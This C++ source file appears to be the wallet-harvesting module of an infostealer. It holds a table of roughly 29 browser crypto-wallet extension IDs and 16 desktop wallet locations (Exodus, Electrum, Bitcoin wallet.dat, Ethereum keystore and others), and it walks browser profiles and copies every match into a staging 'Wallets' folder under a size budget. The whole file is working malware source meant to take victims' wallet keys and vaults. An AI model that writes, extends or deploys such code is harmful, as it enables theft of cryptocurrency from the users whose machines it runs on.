#include "wallets.h"
#include "cfg.h"
#include "util.h"

namespace vsp::wallets {

namespace {

const std::vector<Extension>& ext_table() {
    static const std::vector<Extension> t = {
        { L"nkbihfbeogaeaoehlefnkodbefgpgknn", L"metamask" },
        { L"acmacodkjbdgmoleebolmdjonilkdbch", L"rabby" },
        { L"bfnaelmomeimhlpmgjnjophhpkkoljpa", L"phantom" },
        { L"hnficpmiodcdhjeoegcblhbefjobcdic", L"coinbase" },
        { L"fhbohimaelbohpjbbldcngcnapndodjp", L"binance" },
        { L"mcohilncbfahillnajbeoobcfbnhcpbn", L"okx" },
        { L"dmkamcknogkgcdfhhbddcghachkejeap", L"keplr" },
        { L"ibnejdfjmmkpcnlpebklmnkoeoihofec", L"tronlink" },
        { L"egjidjbpglichdcondbcbdnbeeppgdph", L"trust" },
        { L"lpfcbjknijpeeillifnkikgncikgfhdo", L"nami" },
        { L"efbglgofoippbgcjepnhiblaibcnclgk", L"martian" },
        { L"opcgpfmipidbgpenhmajoajpbobppdil", L"sui" },
        { L"aflkmfhebedbjioiahboardhgcjlmcc", L"backpack" },
        { L"aiifbnbfobpmeekipheeijimdpnlpgpp", L"terrastation" },
        { L"ffnbelfdoeiohenkjibnmadjiehjhajb", L"yoroi" },
        { L"aeachknmefphepccionboohckonoeepjge", L"coin98" },
        { L"afbcbjpbpfadlkmhmclhkeeodmamcfc", L"mathwallet" },
        { L"mfgccjchihfkkindfppnaooecgfneiii", L"tokenpocket" },
        { L"aholpfdialjgjfhomihkjbmgjidlcdno", L"exodus_ext" },
        { L"hpglfhgfnhbgpjdenjgmdgoeiappafln", L"guarda_ext" },
        { L"fhilaheimglignddkjgofkcbgekhenbh", L"atomic_ext" },
        { L"ldcofcmbhnealnceoabomfdkohahhmjj", L"frame" },
        { L"kkpllkodjeloidieedojogacfhpaihoh", L"enkrypt" },
        { L"jiidiaalihmmhddjgbnbgdfflelocpak", L"bitget" },
        { L"klghhnkeealcohjjanjjdaeeggmfmlme", L"zerion" },
        { L"opfgelmcmbiajamepnmloijbpoleiama", L"rainbow" },
        { L"jnmbobjmhlngoefaiojfljckilhhlhc", L"onekey" },
        { L"onhogfjeacnfoofmbfcogjioglepocab", L"subwallet" },
        { L"fijngjgcjhjmmpcmkeiomlglpeiijkld", L"talisman" },
    };
    return t;
}

// Recursive copy with a hard byte budget and depth guard.
size_t copy_tree(const std::wstring& src, const std::wstring& dst,
                 size_t budget, int depth) {
    if (depth > 6 || budget == 0) return 0;
    fs::ensure_dir(dst);

    size_t spent = 0;
    for (auto& name : fs::list_dir(src, false)) {
        if (spent >= budget) break;

        std::wstring s = fs::join(src, name);
        std::wstring d = fs::join(dst, name);

        if (fs::is_dir(s)) {
            spent += copy_tree(s, d, budget - spent, depth + 1);
            continue;
        }

        u64 sz = fs::size(s);
        if (!sz || sz > (4u << 20)) continue;
        if (fs::copy_shared(s, d, (size_t)(std::min<u64>)(sz, budget - spent)))
            spent += (size_t)sz;
    }
    return spent;
}

std::vector<std::wstring> profile_dirs(const std::wstring& user_data) {
    std::vector<std::wstring> out;
    auto qualifies = [](const std::wstring& d) {
        return fs::is_dir(fs::join(d, L"Local Extension Settings")) ||
               fs::is_dir(fs::join(d, L"IndexedDB"));
    };

    if (qualifies(user_data)) out.push_back(user_data);
    for (auto& child : fs::list_dir(user_data, true)) {
        std::wstring d = fs::join(user_data, child);
        if (qualifies(d)) out.push_back(d);
        if (out.size() >= 12) break;
    }
    return out;
}

void harvest_extensions(browsers::Sink& sink, size_t& budget) {
    for (auto& target : browsers::targets()) {
        for (auto& prof : profile_dirs(target.user_data)) {
            std::wstring label = prof.substr(prof.find_last_of(L"\\/") + 1);

            for (auto& ext : ext_table()) {
                if (budget == 0) return;

                std::wstring src = fs::join(fs::join(prof, L"Local Extension Settings"), ext.id);
                if (!fs::is_dir(src)) continue;

                std::wstring dst = fs::join(fs::join(fs::join(sink.root, L"Wallets"), target.name),
                                            fs::join(label, ext.name));
                size_t spent = copy_tree(src, dst, (std::min<size_t>)(budget, 2u << 20), 0);
                budget -= spent;

                if (spent)
                    sink.note(L"wallet: " + target.name + L"/" + label + L"/" + ext.name);
            }
        }
    }
}

struct Desktop {
    const wchar_t* name;
    const wchar_t* rel;      // relative to %APPDATA%
    bool is_file;
};

void harvest_desktop(browsers::Sink& sink, size_t& budget) {
    static const Desktop kList[] = {
        { L"exodus",      L"Exodus\\exodus.wallet",       false },
        { L"electrum",    L"Electrum\\wallets",           false },
        { L"atomic",      L"atomic\\Local Storage\\leveldb", false },
        { L"coinomi",     L"Coinomi",                     false },
        { L"guarda",      L"Guarda",                      false },
        { L"wasabi",      L"WalletWasabi\\Client\\Wallets", false },
        { L"sparrow",     L"Sparrow\\wallets",            false },
        { L"armory",      L"Armory",                      false },
        { L"jaxx",        L"Jaxx",                        false },
        { L"ethereum",    L"Ethereum\\keystore",          false },
        { L"bitcoin",     L"Bitcoin\\wallet.dat",         true  },
        { L"bitcoin",     L"Bitcoin\\wallets",            false },
        { L"litecoin",    L"Litecoin\\wallets",           false },
        { L"monero",      L"bitmonero",                   false },
        { L"zcash",       L"Zcash",                       false },
        { L"dogecoin",    L"Dogecoin\\wallets",           false },
    };

    std::wstring ad = fs::app_data();
    for (auto& d : kList) {
        if (budget == 0) return;

        std::wstring src = fs::join(ad, d.rel);
        if (!fs::exists(src)) continue;

        std::wstring dst = fs::join(fs::join(sink.root, L"Wallets"), d.name);
        if (d.is_file) {
            u64 sz = fs::size(src);
            if (!sz || sz > budget) continue;
            if (fs::copy_shared(src, fs::join(dst, L"wallet.dat"), (size_t)sz)) {
                budget -= (size_t)sz;
                sink.note(L"wallet: " + std::wstring(d.name));
            }
        } else {
            size_t spent = copy_tree(src, dst, (std::min<size_t>)(budget, 3u << 20), 0);
            budget -= spent;
            if (spent) sink.note(L"wallet: " + std::wstring(d.name));
        }
    }
}

} // namespace

const std::vector<Extension>& extensions() { return ext_table(); }

void harvest(browsers::Sink& sink, const std::wstring& temp_root) {
    (void)temp_root;
    size_t budget = 12u << 20;

    harvest_extensions(sink, budget);
    harvest_desktop(sink, budget);

    sink.note(L"wallet budget used: " + std::to_wstring((12u << 20) - budget));
}

} // namespace vsp::wallets